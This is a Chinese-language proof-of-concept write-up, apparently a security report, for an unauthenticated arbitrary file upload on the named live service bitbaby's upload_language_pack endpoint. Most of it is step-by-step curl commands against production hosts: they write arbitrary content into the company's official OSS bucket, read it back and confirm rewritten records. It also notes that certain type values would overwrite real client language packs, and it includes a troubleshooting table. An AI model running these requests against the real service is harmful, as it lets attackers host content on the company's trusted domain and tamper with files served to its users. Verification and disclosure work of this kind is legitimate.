# bitbaby /operations/api/common/upload_language_pack 零鉴权任意文件上传

## 一句话
`POST /operations/api/common/upload_language_pack`（web-api.bitbaby.com 与 api.bitbaby.com 同后端）
匿名 multipart 即可写文件进官方 Alibaba OSS 桶 `bitbaby-public` 的 `language_pack/` 前缀，
并把服务端语言包记录改成指向新文件。

## 前置条件
- 目标 443 可达；零 Cookie / 零 token / 零签名（无任何登录态）。
- multipart 部件名必须为 `file`，另带整数表单字段 `type`。
- 文件名必须是 `<纯数字版本号>.zip`，例如 `77198654321.zip`。
- 内容不做 zip 校验：任意文本也会被接收，并以 `application/zip` 存储。
- `type` 任选未占用值（77/78）先证通路；真实生产类型为 0/1/2（写这几个会覆盖线上语言包记录）。
- 本机有系统代理/mitm 时必须 `curl --noproxy '*'`，否则会 TLS EOF 或拿到代理拦截页。

## 基线对照（先做，避免把兜底路由当成功）
```bash
# 随机动作 → 10001（118B），说明不是全兜底
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/common/zzrand' \
  -H 'Content-Type: application/json' -d '{"a":1}'

# 同 Host 上的上传类接口确实要登录 → 10002 Not logged-in
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/common/upload_img' \
  -F 'file=@a.png' -F 'type=1'
```

## Step 1 · 零凭证上传
```bash
printf 'MARKER-<random>' > 77198654321.zip   # 纯文本即可
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/common/upload_language_pack' \
  -F 'file=@77198654321.zip;type=application/zip' \
  -F 'type=77'
```
期望：
```json
{"code":"0","msg":"Succeed","data":{
  "fileAddress":"https://bitbaby-public.oss-ap-northeast-1.aliyuncs.com/language_pack/77198654321.zip",
  "message":"语言包上传成功"},"succ":true}
```

## Step 2 · 匿名回读 OSS（证明落的是我方内容）
```bash
curl -s --noproxy '*' -D - -o body.bin \
  'https://bitbaby-public.oss-ap-northeast-1.aliyuncs.com/language_pack/77198654321.zip'
```
期望 `HTTP 200` + `Content-Type: application/zip` + 本地 marker（真 zip 时解压后 `en.json` 含 marker）。

## Step 3 · 记录已被改写
```bash
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/common/get_language_pack' \
  -H 'Content-Type: application/json' -d '{"type":77}'
```
期望返回同一 `fileName` / `dataVersion` / `fileAddress`。

## Step 4 · 第二入口
把 Host 换成 `api.bitbaby.com` 重跑 Step 1，同样 `code=0`
（实测 fileAddress 为 `language_pack/66600001.zip`）。

## 判据（三条全中才算成立）
1. `code=="0"` 且 `data.fileAddress` 落在 `bitbaby-public` 桶 `language_pack/` 前缀；
2. 匿名 GET 该地址 200，内容与我方提交字节一致；
3. `get_language_pack` 回吐相同记录。

## 阴性对照 / 失败原因表
| 现象 | 原因 |
|---|---|
| `code=10001` | 动作名不存在；扩展名非 `.zip`；`.zip.jpg` 双扩展；部件名不是 `file`；文件名含路径穿越 |
| `code=10002` Not logged-in | 打到了 `upload_img` / `upload_qrcode`（这两个确实要登录） |
| `code=10020` | 缺 `type` 字段 |
| HTML/SPA 回包 | 被本机代理/WAF 兜底替换，改 `--noproxy '*'` 直连 |

## 影响面与边界
- 官方桶 + 官方域名可托管任意内容（`application/zip`，可信域背书）。
- 可覆盖 type 0/1/2 的真实语言包记录 → 客户端语言包内容可被替换；
  是否形成客户端实际执行取决于前端对语言包（json/html 资源）的二次加载与解析，
  本条已证到「写入 + 记录改写 + 匿名可读」三层，不要再向上编造执行证据。